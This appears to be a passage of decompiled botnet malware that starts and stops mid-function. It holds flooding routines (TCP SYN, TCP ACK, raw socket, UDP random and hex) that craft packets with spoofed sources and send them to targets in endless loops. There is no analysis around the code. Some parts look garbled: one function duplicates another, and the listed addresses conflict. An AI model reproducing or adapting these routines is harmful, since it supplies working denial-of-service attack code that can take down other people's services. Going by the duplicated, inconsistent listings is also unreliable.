          *(undefined2 *)((int)__buf + 0x22) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar8;
          uVar8 = checksum_generic(iVar14,0x14);
          *(undefined2 *)((int)__buf + 0x32) = 0;
          *(undefined2 *)((int)__buf + 0x22) = uVar8;
          uVar8 = checksum_tcpudp(iVar14,(int)__buf + 0x2c,*(undefined2 *)((int)__buf + 0x30),
                                  iVar12 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar8;
          __addr = (sockaddr *)(local_20[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          __addr->sa_family = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,__buf,iVar12 + 0x34,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_socket @ 0804af1f ----
void attack_socket(undefined4 param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 *__buf;
  int *piVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  time_t tVar6;
  long lVar7;
  ssize_t sVar8;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 uVar9;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 extraout_ECX_06;
  uint uVar10;
  undefined1 *puVar11;
  fd_set *pfVar12;
  byte bVar13;
  ushort local_2faa;
  int local_2f9c [2];
  timeval local_2f94;
  sockaddr local_2f8c;
  fd_set local_2f7c;
  int local_2efc [3000];
  int local_1c [3];
  
  bVar13 = 0;
  local_2faa = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar10 = (uint)local_2faa;
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __buf = (undefined1 *)malloc(uVar10);
  local_2f8c.sa_family = 2;
  local_2f8c.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  puVar11 = __buf;
  for (; uVar10 != 0; uVar10 = uVar10 - 1) {
    *puVar11 = 0;
    puVar11 = puVar11 + (uint)bVar13 * -2 + 1;
  }
  piVar2 = local_2efc;
  do {
    *piVar2 = -1;
    piVar4 = piVar2 + 3;
    piVar2[1] = 0;
    piVar2[2] = 0;
    uVar9 = 0;
    piVar2 = piVar4;
    local_2f8c.sa_data._0_2_ = uVar1 << 8 | uVar1 >> 8;
  } while (piVar4 != local_1c);
  do {
    local_2f9c[1] = 4;
    local_2f9c[0] = 0;
    piVar2 = local_2efc;
    do {
      iVar3 = piVar2[1];
      if (iVar3 == 1) {
        local_2f94.tv_usec = 10;
        pfVar12 = &local_2f7c;
        for (iVar3 = 0x20; iVar3 != 0; iVar3 = iVar3 + -1) {
          pfVar12->fds_bits[0] = 0;
          pfVar12 = (fd_set *)((int)pfVar12 + ((uint)bVar13 * -2 + 1) * 4);
        }
        iVar3 = *piVar2;
        local_2f7c.fds_bits[iVar3 / 0x20] = 1 << ((byte)iVar3 & 0x1f);
        local_2f94.tv_sec = 0;
        iVar5 = select(iVar3 + 1,(fd_set *)0x0,&local_2f7c,(fd_set *)0x0,&local_2f94);
        if (iVar5 == 1) {
          getsockopt(iVar3,1,4,local_2f9c,(socklen_t *)(local_2f9c + 1));
          if (local_2f9c[0] == 0) {
            piVar2[1] = 2;
            uVar9 = extraout_ECX_02;
          }
          else {
LAB_0804b1d6:
            close(iVar3);
            piVar2[1] = 0;
            uVar9 = extraout_ECX_06;
LAB_0804b1e8:
            piVar2[2] = 0;
          }
        }
        else {
          if (iVar5 == -1) {
            close(iVar3);
            piVar2[1] = 0;
            piVar2[2] = 0;
          }
          iVar5 = piVar2[2];
          uVar10 = time((time_t *)0x0);
          uVar9 = extraout_ECX_03;
          if (iVar5 + 5U < uVar10) goto LAB_0804b1d6;
        }
      }
      else if (iVar3 == 2) {
        if (local_2faa == 1) {
          lVar7 = rand();
          uVar9 = 400;
          local_2faa = (short)(lVar7 % 400) + 500;
        }
        rand_str(__buf,(uint)local_2faa,uVar9,uVar9);
        iVar3 = *piVar2;
        sVar8 = send(iVar3,__buf,(uint)local_2faa,0x4000);
        uVar9 = extraout_ECX_04;
        if ((sVar8 == -1) && (piVar4 = __errno_location(), uVar9 = extraout_ECX_05, *piVar4 != 0xb))
        goto LAB_0804b1d6;
      }
      else if (iVar3 == 0) {
        iVar3 = socket(2,1,0);
        *piVar2 = iVar3;
        uVar9 = extraout_ECX;
        if (iVar3 != -1) {
          uVar10 = fcntl(iVar3,3,0,iVar3);
          fcntl(iVar3,4,uVar10 | 0x800);
          piVar4 = __errno_location();
          *piVar4 = 0;
          iVar5 = connect(iVar3,&local_2f8c,0x10);
          if ((iVar5 != -1) || (*piVar4 != 0x73)) {
            close(iVar3);
            uVar9 = extraout_ECX_00;
            goto LAB_0804b1e8;
          }
          piVar2[1] = 1;
          tVar6 = time((time_t *)0x0);
          piVar2[2] = tVar6;
          uVar9 = extraout_ECX_01;
        }
      }
      piVar2 = piVar2 + 3;
    } while (piVar2 != local_1c);
  } while( true );
}

// ---- attack_tcp_syn @ 0804b204 ----
void attack_tcp_syn(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  short sVar14;
  undefined2 uVar15;
  void *pvVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  undefined4 uVar22;
  uint uVar23;
  uint uVar24;
  sockaddr *__addr;
  char local_60;
  int local_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804b20d;
  pvVar16 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar18 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_20[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_20,4);
    if (iVar20 != -1) {
      iVar20 = 0;
      while( true ) {
        if ((int)(param_1 & 0xff) <= iVar20) break;
        local_20[0] = iVar20;
        puVar21 = (undefined1 *)calloc(0x80,1);
        *puVar21 = 0x45;
        *(undefined1 **)((int)pvVar16 + iVar20 * 4) = puVar21;
        *(undefined2 *)(puVar21 + 2) = 0x3c00;
        puVar21[1] = uVar1;
        *(ushort *)(puVar21 + 4) = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
        puVar21[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(undefined2 *)(puVar21 + 0x28) = 0x402;
        *(int *)(puVar21 + 0xc) = iVar19;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar20 * 0x18);
        *(ushort *)(puVar21 + 0x14) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        *(ushort *)(puVar21 + 0x16) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(uint *)(puVar21 + 0x18) = (uint)CONCAT11((char)iVar17,(char)((uint)iVar17 >> 8));
        *(ushort *)(puVar21 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar21 + 0x20) & 0xc00f;
        uVar13 = rand_next();
        *(undefined4 *)(puVar21 + 0x2c) = 0xa080204;
        sVar14 = (uVar13 & 0xf) + 0x578;
        *(ushort *)(puVar21 + 0x2a) = CONCAT11((char)sVar14,(char)((ushort)sVar14 >> 8));
        uVar22 = rand_next();
        *(undefined4 *)(puVar21 + 0x38) = 0x6030301;
        *(undefined4 *)(puVar21 + 0x30) = uVar22;
        *(undefined4 *)(puVar21 + 0x34) = 0;
        iVar20 = local_20[0] + 1;
      }
      do {
        for (local_20[0] = 0; local_20[0] < (int)(param_1 & 0xff); local_20[0] = local_20[0] + 1) {
          __buf = *(void **)((int)pvVar16 + local_20[0] * 4);
          uVar23 = local_20[0] * 0x18 + param_2;
          if (*(byte *)(uVar23 + 0x14) < 0x20) {
            uVar23 = *(uint *)(uVar23 + 0x10);
            uVar24 = rand_next();
            uVar23 = (uVar24 >> (*(byte *)(param_2 + 0x14 + local_20[0] * 0x18) & 0x1f)) +
                     (uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 << 0x18);
            uVar23 = uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                     uVar23 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar23;
          }
          if (iVar19 == -1) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0xc) = uVar23;
          }
          if (sVar4 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar23;
          }
          if (sVar5 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar23;
          }
          if (sVar6 == -1) {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar23;
          }
          if (iVar17 == 0xffff) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0x18) = uVar23;
          }
          if (iVar18 == 0xffff) {
            uVar23 = rand_next();
            *(uint *)((int)__buf + 0x1c) = uVar23;
          }
          local_60 = (char)uVar7;
          if (local_60 != '\0') {
            uVar23 = rand_next();
            *(short *)((int)__buf + 0x26) = (short)uVar23;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14,uVar23,uVar23);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar15;
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_20[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_ack @ 0804b611 ----
void attack_tcp_ack(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  uint uVar22;
  uint uVar23;
  undefined4 uVar24;
  sockaddr *__addr;
  undefined4 extraout_ECX;
  undefined4 uVar25;
  undefined8 uVar26;
  char local_68;
  int local_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804b61a;
  pvVar15 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_20[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_20,4);
    if (iVar20 != -1) {
      iVar20 = 0;
      local_68 = (char)uVar10;
      while( true ) {
        if ((int)(param_1 & 0xff) <= iVar20) break;
        local_20[0] = iVar20;
        puVar21 = (undefined1 *)calloc(0x5e6,1);
        *puVar21 = 0x45;
        *(undefined1 **)((int)pvVar15 + iVar20 * 4) = puVar21;
        puVar21[1] = uVar1;
        *(ushort *)(puVar21 + 2) =
             CONCAT11((char)(iVar18 + 0x28),(char)((uint)(iVar18 + 0x28) >> 8));
        *(ushort *)(puVar21 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        puVar21[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(int *)(puVar21 + 0xc) = iVar19;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar20 * 0x18);
        *(ushort *)(puVar21 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar21 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(uint *)(puVar21 + 0x18) = (uint)CONCAT11((char)iVar16,(char)((uint)iVar16 >> 8));
        *(ushort *)(puVar21 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar21 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar21 + 0x22) = uVar14;
        if (local_68 != '\0') {
          puVar21[0x21] = puVar21[0x21] | 8;
        }
        rand_str(puVar21 + 0x28,iVar18,extraout_ECX,extraout_ECX);
        iVar20 = local_20[0] + 1;
      }
      do {
        for (local_20[0] = 0; local_20[0] < (int)(param_1 & 0xff); local_20[0] = local_20[0] + 1) {
          __buf = *(void **)((int)pvVar15 + local_20[0] * 4);
          uVar22 = local_20[0] * 0x18 + param_2;
          iVar20 = (int)__buf + 0x14;
          if (*(byte *)(uVar22 + 0x14) < 0x20) {
            uVar22 = *(uint *)(uVar22 + 0x10);
            uVar23 = rand_next();
            iVar20 = local_20[0] * 0x18;
            uVar22 = (uVar23 >> (*(byte *)(param_2 + 0x14 + iVar20) & 0x1f)) +
                     (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18);
            uVar22 = uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar22;
          }
          uVar26 = CONCAT44(iVar20,uVar22);
          if (iVar19 == -1) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0xc) = (int)uVar26;
          }
          if (sVar5 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar26;
          }
          if (sVar6 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar26;
          }
          if (sVar7 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar26;
          }
          if (iVar16 == 0xffff) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0x18) = (int)uVar26;
          }
          if (iVar17 == 0xffff) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0x1c) = (int)uVar26;
          }
          uVar25 = (undefined4)((ulonglong)uVar26 >> 0x20);
          uVar24 = (undefined4)uVar26;
          if (cVar4 != '\0') {
            uVar24 = rand_str((int)__buf + 0x28,iVar18,uVar25,uVar25);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14,uVar24,uVar24);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar14;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   CONCAT11((char)(iVar18 + 0x14),(char)((uint)(iVar18 + 0x14) >> 8)
                                           ),iVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(local_20[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcpstream @ 0804ba68 ----
void attack_tcpstream(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  void *pvVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  uint uVar22;
  uint uVar23;
  undefined4 uVar24;
  sockaddr *__addr;
  undefined4 extraout_ECX;
  undefined4 uVar25;
  undefined8 uVar26;
  char cStack_68;
  int aiStack_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804b61a;
  pvVar15 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    aiStack_20[0] = 1;
    iVar20 = setsockopt(__fd,0,3,aiStack_20,4);
    if (iVar20 != -1) {
      iVar20 = 0;
      cStack_68 = (char)uVar10;
      while( true ) {
        if ((int)(param_1 & 0xff) <= iVar20) break;
        aiStack_20[0] = iVar20;
        puVar21 = (undefined1 *)calloc(0x5e6,1);
        *puVar21 = 0x45;
        *(undefined1 **)((int)pvVar15 + iVar20 * 4) = puVar21;
        puVar21[1] = uVar1;
        *(ushort *)(puVar21 + 2) =
             CONCAT11((char)(iVar18 + 0x28),(char)((uint)(iVar18 + 0x28) >> 8));
        *(ushort *)(puVar21 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        puVar21[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar21 + 6) = 0x40;
        }
        puVar21[9] = 6;
        *(int *)(puVar21 + 0xc) = iVar19;
        *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(param_2 + 0x10 + iVar20 * 0x18);
        *(ushort *)(puVar21 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar21 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(uint *)(puVar21 + 0x18) = (uint)CONCAT11((char)iVar16,(char)((uint)iVar16 >> 8));
        *(ushort *)(puVar21 + 0x20) =
             (uVar13 & 1) << 8 | 0x50 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar21 + 0x20) & 0xc00f;
        uVar14 = rand_next();
        *(undefined2 *)(puVar21 + 0x22) = uVar14;
        if (cStack_68 != '\0') {
          puVar21[0x21] = puVar21[0x21] | 8;
        }
        rand_str(puVar21 + 0x28,iVar18,extraout_ECX,extraout_ECX);
        iVar20 = aiStack_20[0] + 1;
      }
      do {
        for (aiStack_20[0] = 0; aiStack_20[0] < (int)(param_1 & 0xff);
            aiStack_20[0] = aiStack_20[0] + 1) {
          __buf = *(void **)((int)pvVar15 + aiStack_20[0] * 4);
          uVar22 = aiStack_20[0] * 0x18 + param_2;
          iVar20 = (int)__buf + 0x14;
          if (*(byte *)(uVar22 + 0x14) < 0x20) {
            uVar22 = *(uint *)(uVar22 + 0x10);
            uVar23 = rand_next();
            iVar20 = aiStack_20[0] * 0x18;
            uVar22 = (uVar23 >> (*(byte *)(param_2 + 0x14 + iVar20) & 0x1f)) +
                     (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18);
            uVar22 = uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 * 0x1000000;
            *(uint *)((int)__buf + 0x10) = uVar22;
          }
          uVar26 = CONCAT44(iVar20,uVar22);
          if (iVar19 == -1) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0xc) = (int)uVar26;
          }
          if (sVar5 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar26;
          }
          if (sVar6 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 0x14) = (short)uVar26;
          }
          if (sVar7 == -1) {
            uVar26 = rand_next();
            *(short *)((int)__buf + 0x16) = (short)uVar26;
          }
          if (iVar16 == 0xffff) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0x18) = (int)uVar26;
          }
          if (iVar17 == 0xffff) {
            uVar26 = rand_next();
            *(int *)((int)__buf + 0x1c) = (int)uVar26;
          }
          uVar25 = (undefined4)((ulonglong)uVar26 >> 0x20);
          uVar24 = (undefined4)uVar26;
          if (cVar4 != '\0') {
            uVar24 = rand_str((int)__buf + 0x28,iVar18,uVar25,uVar25);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14,uVar24,uVar24);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar14;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   CONCAT11((char)(iVar18 + 0x14),(char)((uint)(iVar18 + 0x14) >> 8)
                                           ),iVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(aiStack_20[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udprand @ 0804ba6d ----
void attack_udprand(uint param_1,sockaddr *param_2,undefined1 param_3,undefined4 param_4)

{
  int *piVar1;
  char cVar2;
  short sVar3;
  short sVar4;
  undefined2 uVar5;
  undefined2 uVar6;
  int *piVar7;
  uint uVar8;
  int __fd;
  uint uVar9;
  uint uVar10;
  undefined *__buf;
  int iVar11;
  sockaddr *psVar12;
  size_t __n;
  int *piVar13;
  byte bVar14;
  sockaddr local_2c;
  undefined4 uStack_14;
  
  bVar14 = 0;
  uStack_14 = 0x804ba76;
  piVar7 = (int *)calloc(param_1 & 0xff,4);
  sVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar2 = attack_get_opt_int(param_3,param_4,1,1);
  psVar12 = &local_2c;
  for (iVar11 = 4; iVar11 != 0; iVar11 = iVar11 + -1) {
    psVar12->sa_family = 0;
    psVar12->sa_data[0] = '\0';
    psVar12->sa_data[1] = '\0';
    psVar12 = (sockaddr *)((int)psVar12 + ((uint)bVar14 * -2 + 1) * 4);
  }
  uVar5._1_1_ = (char)sVar4;
  uVar5._0_1_ = (char)((ushort)sVar4 >> 8);
  if (sVar4 == -1) {
    uVar5 = rand_next();
  }
  iVar11 = 0;
  while( true ) {
    if ((int)(param_1 & 0xff) <= iVar11) {
      if (cVar2 == '\0') {
        __buf = &DAT_080bc000;
        __n = 0x32;
      }
      else {
        __n = uVar8 & 0xffff;
        __buf = (undefined *)malloc(__n + 1);
        rand_str(__buf,__n);
      }
      piVar1 = piVar7;
      do {
        do {
          piVar13 = piVar1;
          piVar1 = piVar7;
        } while (piVar13 == piVar7 + (param_1 & 0xff));
        send(*piVar13,__buf,__n,0x4000);
        piVar1 = piVar13 + 1;
      } while( true );
    }
    uVar6 = CONCAT11((char)sVar3,(char)((ushort)sVar3 >> 8));
    if (sVar3 == -1) {
      uVar6 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar6;
    __fd = socket(2,2,0);
    piVar7[iVar11] = __fd;
    if (__fd == -1) break;
    local_2c.sa_family = 2;
    local_2c.sa_data[2] = '\0';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\0';
    local_2c.sa_data._0_2_ = uVar5;
    bind(__fd,&local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar10._0_2_ = param_2[1].sa_family;
      uVar10._2_1_ = param_2[1].sa_data[0];
      uVar10._3_1_ = param_2[1].sa_data[1];
      uVar9 = rand_next();
      uVar10 = (uVar9 >> (param_2[1].sa_data[2] & 0x1fU)) +
               (uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 << 0x18)
      ;
      *(uint *)(param_2->sa_data + 2) =
           uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 0804bc45 ----
void attack_udphex(uint param_1,sockaddr *param_2,undefined1 param_3,undefined4 param_4)

{
  byte bVar1;
  short sVar2;
  short sVar3;
  ushort uVar4;
  undefined2 uVar5;
  void *pvVar6;
  void *pvVar7;
  uint uVar8;
  void *pvVar9;
  int __fd;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint extraout_EDX;
  uint extraout_EDX_00;
  uint extraout_EDX_01;
  sockaddr *psVar13;
  byte bVar14;
  uint uVar15;
  sockaddr local_2c;
  undefined4 uStack_14;
  
  bVar14 = 0;
  uStack_14 = 0x804bc4e;
  pvVar6 = calloc(param_1 & 0xff,4);
  pvVar7 = calloc(param_1 & 0xff,4);
  sVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  bVar1 = attack_get_opt_int(param_3,param_4,1,1);
  psVar13 = &local_2c;
  for (iVar12 = 4; iVar12 != 0; iVar12 = iVar12 + -1) {
    psVar13->sa_family = 0;
    psVar13->sa_data[0] = '\0';
    psVar13->sa_data[1] = '\0';
    psVar13 = (sockaddr *)((int)psVar13 + ((uint)bVar14 * -2 + 1) * 4);
  }
  uVar11 = (uint)(ushort)(sVar3 + 1U);
  uVar15 = (uint)CONCAT11((char)sVar3,(char)((ushort)sVar3 >> 8));
  if ((ushort)(sVar3 + 1U) == 0) {
    uVar4 = rand_next(uVar15);
    uVar15 = (uint)uVar4;
    uVar11 = extraout_EDX;
  }
  iVar12 = 0;
  while( true ) {
    if ((int)(param_1 & 0xff) <= iVar12) {
      uVar15 = (uint)bVar1;
      do {
        for (uVar10 = 0; (param_1 & 0xff) != uVar10; uVar10 = uVar10 + 1) {
          pvVar9 = *(void **)((int)pvVar6 + uVar10 * 4);
          if ((char)uVar15 != '\0') {
            rand_str(pvVar9,uVar8 & 0xffff,uVar11,uVar11);
          }
          send(*(int *)((int)pvVar7 + uVar10 * 4),pvVar9,uVar8 & 0xffff,0x4000);
